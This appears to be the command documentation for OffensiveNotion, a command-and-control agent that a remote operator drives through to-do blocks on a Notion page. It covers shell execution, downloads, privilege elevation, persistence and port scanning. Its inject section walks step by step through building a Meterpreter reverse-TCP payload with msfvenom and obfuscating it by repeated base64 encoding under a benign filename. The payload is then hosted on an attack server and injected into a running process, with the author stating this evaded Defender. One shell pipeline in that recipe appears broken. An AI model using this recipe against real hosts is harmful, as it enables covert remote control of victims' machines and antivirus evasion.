Once an agent has checked in to your listener page and you have a session on the target, how do you interact with it?

## Basic Command Usage
All agent commands are interpreted and executed by using this syntax on the agent session page:

![image](https://user-images.githubusercontent.com/6811816/155021780-9eaf7454-89ee-479f-9860-98fccc058911.png)

The `todo` item has no 🎯 icon, so will not yet be executed by the agent.

That means that from the agent's page, make a To-Do block (use the keyboard shortcut `/todo` and select from the list), then enter your command, then add the 🎯 emoji at the end. The agent identifies a to-do block with a target emoji in it as a command to execute on the host.

Once a command is executed, the to-do block is checked and the output is added to the page in a code block:

![image](https://user-images.githubusercontent.com/6811816/155021950-df43bfbc-dd21-4503-b35f-dfce0a6b8f65.png)

If you want to rerun the same command, uncheck the box and it will run at the next check-in!

![image](https://user-images.githubusercontent.com/6811816/155022003-c4e70715-bd4e-4b0e-9558-4a7efbfd2de0.png)

![image](https://user-images.githubusercontent.com/6811816/155022025-337ca0a8-e72b-4ea3-87ff-ac7ff8dfab91.png)

**Note:** the agent only interprets a to-do block as a command if it is in the outer-most section of the page. So if your command is not running, try hitting escape until the to-do block is sitting furthest to the left on the page. If you put a to-do block as a child of another block on the page, the agent will not interpret it:

![image](https://user-images.githubusercontent.com/6811816/155022072-098f032a-6ab5-4950-9df5-76a330eeb10a.png)

The indendation denotes the second command is actually a child of the first, and won't be executed.

![image](https://user-images.githubusercontent.com/6811816/155022138-6916c725-86e5-451b-8004-fadae5867cc8.png)

There we go.

# Commands
These are all of the available commands for the agent, what they do, their usage, and some examples.

## `cd`
**Usage:** `cd [dir]`

**Description:** Changes directory without invoking the shell. Relative paths are accepted.

**Options:**

**Examples:**

![image](https://user-images.githubusercontent.com/6811816/155022432-6c539989-1f1b-432c-a4bf-9c7e93315a9f.png)


## `download`
**Usage:** `download [url] [[path]]` 

**Description:** Downloads file from a url. If `[path]` is provided, that is where the file will be written, if it can be. If `[path]` is not provided, the final component of the URI will be used as the filename.

**Options:**

**Examples:**

![image](https://user-images.githubusercontent.com/6811816/155026225-eb0eb0af-1647-430b-b041-68a935a74ce6.png)

Don't forget to remove the auto-generated link from the URL, or OffensiveNotion won't be able to parse it.

![image](https://user-images.githubusercontent.com/6811816/155026344-9d3376e1-cfea-408f-bec6-cf59f373ade3.png)

![image](https://user-images.githubusercontent.com/6811816/155026371-fb037c24-2b4c-4d2b-b023-390866a43cc5.png)

Hey look! There it is.

## `elevate`
**Usage:** `elevate [method] [[params]]`

**Description:** Attempt to elevate permissions using the designated `method`. Available methods depend on platform.

**Options:**

**Examples:**

## `getprivs`
**Usage:**

**Description:**

**Options:**

**Examples:**

## `inject` (Windows Only)
**Usage:** `inject [url] [pid] [b64_iterations]`

**Description:** Injects shellcode into the given PID using process injection (`CreateRemoteThread`). The shellcode is downloaded from `[url]` and injected into the given `[pid]`. The command expects a file of comma-separated hex values, encoded in base64 `[b64_iterations]` number of times. This technique allows the shellcode to bypass Defender detections quite effectively.

An example process for creating the file might be:

```bash
# Create the payload
msfvenom -p x64/windows/meterpreter_reverse_tcp -f csharp -o payload.cs LHOST=<your listener> LPORT=<listening port>
```
Then remove any characters that are not `0xNN` or `,`. Save this as a new file, like `note.txt` or something else benign-looking.

```bash
# Remove unwanted characters from the msfvenom output
sed -i "s/[^0x0-9a-z]//g" payload.cs | tail -n+2 > note.txt
```
Then encode the data `[b64_iterations]` number of times.

```bash
# Encode the data (-w 0 keeps newlines out). Here we'll do 3 times
base64 -w 0 note.txt | base64 -w 0 | base64 -w 0 > note_encoded.txt
```
The payload can then be hosted anywhere you like, including on a Notion page!

**Options:**

**Examples:**

Using the steps listed above, I've created a file, `note.txt`, which is a Meterpreter shellcode represented as `0x` hexcodes, separated by commas, and base64 encoded three times. I'll begin by hosting this file on my attack server on port `9999`.

![image](https://user-images.githubusercontent.com/6811816/155029171-5d47b553-8f8f-421d-b940-953566d33682.png)

At the same time, I configure Metasploit to await my callback on the `LPORT` I configured when making the payload with `msfvenom`.

![image](https://user-images.githubusercontent.com/6811816/155029264-a7088762-5d8f-495c-a72e-31f0845a8c3b.png)

And run the listener.

![image](https://user-images.githubusercontent.com/6811816/155029484-93447e50-438a-487c-878c-5186e6745bd9.png)

To inject, we need something to inject into. Let's get a process using `ps`.

![image](https://user-images.githubusercontent.com/6811816/155029567-f75cb807-ea23-4473-8aed-0927996584a3.png)

Looks like Notion is actually running. Great, let's use that.

![image](https://user-images.githubusercontent.com/6811816/155031783-29c80b5e-143d-4162-8599-800c8952d4bf.png)

Don't forget to remove that hyperlink! 

![image](https://user-images.githubusercontent.com/6811816/155031815-e209c5e3-0bb6-4f54-b11e-38f4f737ce70.png)

Aaand jackpot.

![image](https://user-images.githubusercontent.com/6811816/155031864-5ad8a80c-2889-49b1-b610-5ea9c791d24f.png)

Defender was on the entire time for this example, and didn't make a peep.

## `persist`
**Usage:** `persist [method] [[params]]`

**Description:** Gain persistence via a number of different `method`s. Available techniques vary depending on platform.

**Options:**

**Examples:**




## `portscan`
**Usage:** `portscan [IP/CIDR] [allport (true/false)] [concurrency] [timeout]`

**Description:** Initiates a rapid TCP portscan for a single target IP, or a CIDR-notated subnet.

**Options:**

**Examples:**

* Scan common ports on a `/24` subnet: `portscan 192.168.1.0/24 false 10 0`
* Scan all ports on a single target, slowing down the scanner: `portscan 192.168.1.12 true 10 5`

![image](https://user-images.githubusercontent.com/6811816/155026596-63887fde-7557-47f5-8033-f0a1370071f9.png)

Here we're scanning a local network for common ports. 

![image](https://user-images.githubusercontent.com/6811816/155027352-28f59695-56dd-4904-a956-c50edefd54e5.png)

## `ps`
**Usage:** `ps`

**Description:** Lists processes. Returns the PID and process name of each discovered process. This command does not use the shell. Note however that this command produces large outputs, and Notion limits each block to 2000 characters, and blocks to having 100 maximum children. You may want to delete or save this info elsewhere after it's produced to keep the page clean.

**Options:**

**Examples:**

![image](https://user-images.githubusercontent.com/6811816/155027505-71d2b14e-14e2-4e9d-a545-f70c7086f2cf.png)

## `pwd`
**Usage:** `pwd`

**Description:** Prints working directory. Does not use the shell to do so.

**Options:**

**Examples:**

![image](https://user-images.githubusercontent.com/6811816/155027596-efa64fe2-6c22-48ab-9f51-87b07b82f694.png)

Does what it says on the tin.

## `runas`
**Usage:**

**Description:**

**Options:**

**Examples:**

## `save`
**Usage:** `save [path]`

**Description:** Saves the running config to a file at `[path]`. Useful for persisting with a modified config, or for testing purposes. The resulting config file is JSON and readable in plaintext, so beware!

**Options:**

**Examples:**

![image](https://user-images.githubusercontent.com/6811816/155027920-d17a0a33-cee5-4502-9f9b-1248f02e3075.png)

## `shell`
**Usage:** `shell [command] `

**Description:** Executes the given shell command. Output or error will be returned. On Linux, executes the command by calling `/bin/bash`. On Windows, executes the command by calling `cmd.exe`

**Options:**

**Examples:**

![image](https://user-images.githubusercontent.com/6811816/155027693-5069fc0b-fee8-4e51-9ca0-aa84f956d22b.png)

## `shutdown`
**Usage:** `shutdown`

**Description:** Shuts down the agent. Stops the agent process on the host. No further commands can be issued to the agent.

**Options:**

**Examples:**

## `sleep`
**Usage:** `sleep [sleep_time] [jitter_range]`

**Description:** Modifies the running config for `sleep_time` and `jitter_range`, altering the polling frequency of the agent. Both values are in seconds.

**Options:**

**Examples:**

![image](https://user-images.githubusercontent.com/6811816/155028096-df83ce74-a1e5-4164-993e-9c0c516f402b.png)

